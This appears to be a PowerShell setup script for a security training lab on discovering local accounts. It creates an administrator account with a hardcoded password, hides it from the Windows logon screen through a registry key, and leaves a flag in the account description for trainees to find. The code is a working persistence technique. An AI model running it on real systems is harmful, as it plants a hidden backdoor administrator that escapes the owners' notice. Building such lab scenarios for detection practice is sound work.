# T1087.001 Setup Script (Windows)
# Scenario: A rogue local administrator account hidden from the logon screen.

$UserName = "IT_Admin_Backup_99"
$Password = ConvertTo-SecureString "R0gueP@ssw0rd!2026" -AsPlainText -Force
$Description = "Legacy Sync Account. flag{local_account_discovered_1087}"
$FullName = "Legacy Sync"

# 1. Create the rogue local user
New-LocalUser -Name $UserName -Password $Password -Description $Description -FullName $FullName | Out-Null

# 2. Add the user to the local Administrators group for persistence
Add-LocalGroupMember -Group "Administrators" -Member $UserName | Out-Null

# 3. Hide the account from the Windows logon screen to maintain stealth
$RegPath = "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\SpecialAccounts\UserList"
if (-not (Test-Path $RegPath)) { 
    New-Item -Path $RegPath -Force | Out-Null 
}
New-ItemProperty -Path $RegPath -Name $UserName -Value 0 -PropertyType DWord -Force | Out-Null

Write-Host "T1087.001 Setup Complete."